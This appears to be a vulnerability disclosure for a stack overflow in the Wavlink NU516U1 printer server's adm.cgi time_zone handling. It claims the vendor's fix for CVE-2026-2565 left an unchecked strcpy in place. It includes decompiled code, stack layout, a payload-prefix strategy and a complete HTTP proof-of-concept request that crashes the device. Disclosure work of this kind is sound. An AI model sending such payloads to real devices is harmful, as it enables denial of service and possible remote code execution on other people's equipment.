# Stack-based Buffer Overflow Vulnerability via "time_zone" Parameter in `sub_407950` Function of `adm.cgi` Interface on Wavlink NU516U1 (V260227)

## [IMPORTANT NOTICE FOR REVIEWERS: PLEASE DO NOT REJECT AS A DUPLICATE!]

### This report submits a brand new "Incomplete Fix / Patch Bypass" vulnerability.

Although this vulnerability and CVE-2026-2565 both exist within the NTP setting function of `adm.cgi` and share the same trigger parameter (`time_zone`), **this issue occurs in the vendor's latest patched firmware (V260227).** The vendor changed the processing function in the latest version (from `sub_40785C` in the old version to `sub_407950` in the new version) and attempted to use `snprintf` to fix the overflow risk at the end of the code. However, they fatally missed the `strcpy` overflow point at the beginning of the function. This vulnerability proves that the vendor's latest security patch is invalid, and attackers can still achieve unauthenticated (or unauthorized) remote code execution.

------

### Vulnerability Overview

- **Vendor:** Wavlink
- **Product:** NU516U1
- **Affected Version:** WINSTAR_NU516U1-WO-A-2026-02-27-2fcf6ae-mt7628-squashfs-sysupgrade (Firmware Version: M16U1_V260227) **[Latest Version]**
- **Vulnerability Type:** Stack-based Buffer Overflow (Incomplete Fix / Patch Bypass)
- **Product Purpose:** USB Printer Server
- **Firmware download address**: [https://docs.wavlink.xyz/Firmware/?category=USB+Printer+Server&model=all](https://docs.wavlink.xyz/Firmware/?category=USB+Printer+Server&model=WL-NU516U1-A)
- **Vulnerability Entry Point:** `adm.cgi` component
- **Default Login Password:** admin

### Vulnerability Basic Information

- **Vulnerable Function:** `sub_407950` (The function handling NTP and timezone settings in the new version)
- **Vulnerability Point:** `strcpy(v30, v4);`
- **Trigger Parameter:** `time_zone` (corresponds to variable `v4`)
- **Prerequisite:** `dstEnabled` must be "1" to enter the branch containing `strcpy`.

### Core Comparison: In-depth Analysis of the Official "Invalid Patch"

In the old version (V251208, corresponding to CVE-2026-2565), the function handling `page=ntp` was `sub_40785C`. In the latest version (V260227), the logic was migrated to `sub_407950`.

By comparing the decompiled pseudocode of the old and new firmware, the vendor's patching mistake is clearly visible: the developers only fixed the `sprintf` overflow risk at the end of the function, but completely ignored the unverified `strcpy` at the beginning of the function.

#### 1. Before Patch (Old Version V251208 - Function sub_40785C):

```
  // [Vulnerability Point 1: Unverified strcpy]
  memset(v31, 0, sizeof(v31));
  strcpy(v31, v4); // v4 is the user-input ultra-long time_zone string, v31 size is 16 bytes

  // ... [Intermediate processing logic] ...

  // [Vulnerability Point 2: Dangerous sprintf]
  if ( v21 < 0 )
    sprintf(v32, "UTC-%0*d:%s", 2, -v21, v16); 
  else
    sprintf(v32, "UTC+%0*d:%s", 2, v21, v16);
```

#### 2. After Patch (Latest Version V260227 - Function sub_407950):

```
  // [Remaining Vulnerability Point: Unverified strcpy was completely untouched!]
  memset(v31, 0, sizeof(v31));
  memset(v30, 0, sizeof(v30));
  strcpy(v30, v4); // <--- Fatal Error: The ultra-long input is still copied into the 16-byte v30 here

  // ... [Intermediate processing logic] ...

  // [The part the vendor considers fixed: Replaced with safe snprintf]
  if ( v21 < 0 )
    snprintf(v31, 16, "UTC-%0*d:%s", 2, -v21, v16); // The vendor added a 16-byte length limit
  else
    snprintf(v31, 16, "UTC+%0*d:%s", 2, v21, v16);
```

**Conclusion:** The official patch is completely invalid. The attacker does not even need to reach the `snprintf` location; the program's stack frame is already completely destroyed during the execution of `strcpy(v30, v4)`.

### Differences and Relationship with the Old Version (CVE-2026-2565)

In the old version (V251208), the processing function is `sub_40785C`. There were two potential overflow points in this function:

1. `strcpy(v31, v4);` at the beginning.
2. `sprintf(v32, ...)` at the end.

In this newly reported latest version (V260227), the processing function changed to `sub_407950`. The vendor's security developers noticed the `sprintf` risk at the end and replaced it with a safe `snprintf(v31, 16, ...)`, strictly limiting the length.

However, the vendor completely missed the more direct and fatal `strcpy(v30, v4)` at the beginning of the function. Attackers can still construct a malicious `time_zone` string to directly overflow the `v30` buffer, thereby hijacking the program's execution flow.

### Vulnerability Description

Under the MIPS 32-bit architecture, the `sub_407950` function allocates a fixed-size buffer `v30` (16 bytes, defined as `_DWORD v30[4]`) on the stack. The program uses `sub_40B48C` to extract the `time_zone` string from the user's POST request (assigned to `v4`).

In the logic branch handling Daylight Saving Time (`dstEnabled == "1"`), the program directly calls `strcpy(v30, v4)` without performing any bounds checking on the length of the user-input string. An attacker can break through the boundary of `v30` by sending an ultra-long string exceeding 15 bytes (reserving 1 byte for `\x00`), sequentially overwriting adjacent local variables and saved register values, and ultimately precisely overwriting the return address (`$ra`) on the stack, achieving remote code execution.

### Memory Layout Restoration (Normal vs. Overflow)

According to the definition order of variables and stack offsets in the latest version's code (`v30` is located at `sp+0x30`, `v31` is located at `sp+0x40`), the memory layout is as follows:

**1. Normal Stack Layout (From Low to High Address)**

| **Stack Offset** | **Variable/Content** | **Size** | **Description**                                              |
| ---------------- | -------------------- | -------- | ------------------------------------------------------------ |
| `$sp + 0x30`     | `v30`                | 16 bytes | **Vulnerability starting point**, preset to store the time zone string. |
| `$sp + 0x40`     | `v31`                | 16 bytes | Adjacent buffer (now safely written via snprintf).           |
| `$sp + 0x50`     | `v32`                | 4 bytes  | Pointer to `NTPSync`.                                        |
| ...              | Other variables      | Various  | Temporary pointer/variable area.                             |
| `$sp + Frame`    | Saved `$ra`          | 4 bytes  | Backup of the function return address register.              |

**2. Overflow Overwrite Path**

When inputting a Payload like `UTC+8C1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA` (total length nearly 50 bytes):

- The first 16 bytes fill `v30`.
- The subsequent data starts to submerge `v31` and `v32`, penetrating the entire stack frame.
- Ultimately overwriting the `$ra` at the top. Since the overwritten local variables are called later in the function at `atoi`, the program will generate an out-of-bounds memory access and throw a Segmentation Fault (manifesting at the HTTP level as a 500 Internal Server Error response or a direct connection reset).

### Prefix Construction Strategy (Bypassing Execution Flow Detection)

To ensure the Payload smoothly reaches the `return` instruction at the bottom of the function to trigger the `$ra` hijack, without crashing midway, a legitimate prefix must be constructed:

**1. Legitimate Prefix Segment `UTC+8C1:`**

- `C`: Satisfies the first split of `strtok(v30, "C")`, preventing a null pointer.
- `1`: Acts as a legitimate input for `atoi`, preventing a crash caused by illegal number conversion.
- `:`: Satisfies the second split of `strtok(0, ":")`.

**2. Overflow Padding Segment `AAAA...`**

Immediately following the legitimate prefix, the stack space is overwritten using a large number of 'A' characters.

### Vulnerable Code Snippet (sub_407950)

```
int __fastcall sub_407950(int a1)
{
  // ... [Variable declarations omitted] ...
  _DWORD v30[4]; // [sp+30h] [-28h] BYREF  <-- 16-byte stack buffer
  _DWORD v31[4]; // [sp+40h] [-18h] BYREF
  const char *v32; // [sp+50h] [-8h]

  v2 = sub_40B48C("time_zone", a1, 1);
  v4 = (const char *)strdup(v2); // Extracts user input
  // ...
  v8 = sub_40B48C("dstEnabled", a1, 1);
  v10 = (const char *)strdup(v8);
  
  // ...
  if ( !strcmp(v10, "1") ) // Enters Daylight Saving Time logic
  {
    memset(v31, 0, sizeof(v31));
    memset(v30, 0, sizeof(v30));
    strcpy(v30, v4);  // [Vulnerability Trigger Point]: Copies unverified v4 directly into the 16-byte v30

    // ... [Intermediate strtok and atoi processing] ...

    if ( v21 < 0 )
      snprintf(v31, 16, "UTC-%0*d:%s", 2, -v21, v16); // The vendor used snprintf here attempting to fix the vulnerability, but ignored the strcpy above
    else
      snprintf(v31, 16, "UTC+%0*d:%s", 2, v21, v16);
      
    // ...
  }
  // ...
}
```

### Vulnerability Verification Packet (PoC)

A valid Cookie needs to be set in the HTTP request to trigger the vulnerability (or it can be triggered directly in an environment where authentication is bypassed).

**Overflow Payload (Triggers 500 Crash):**

When passing a padding of 40 `A`s, the stack frame is destroyed, and the program crashes returning a 500 Internal Server Error, proving that the code execution flow has been hijacked.

```
POST /cgi-bin/adm.cgi HTTP/1.1
Host: usblogin.link
Content-Length: 85
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://usblogin.link
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Referer: http://usblogin.link/html/firewall.shtml
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=467623173
Connection: close

page=ntp&ntpEnabled=1&dstEnabled=1&time_zone=UTC+8C1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

![image.png](https://cdn.nlark.com/yuque/0/2026/png/25400303/1773134750108-fb2b7b4f-3c10-463c-9b40-fc92018ba0b2.png?x-oss-process=image%2Fformat%2Cwebp)
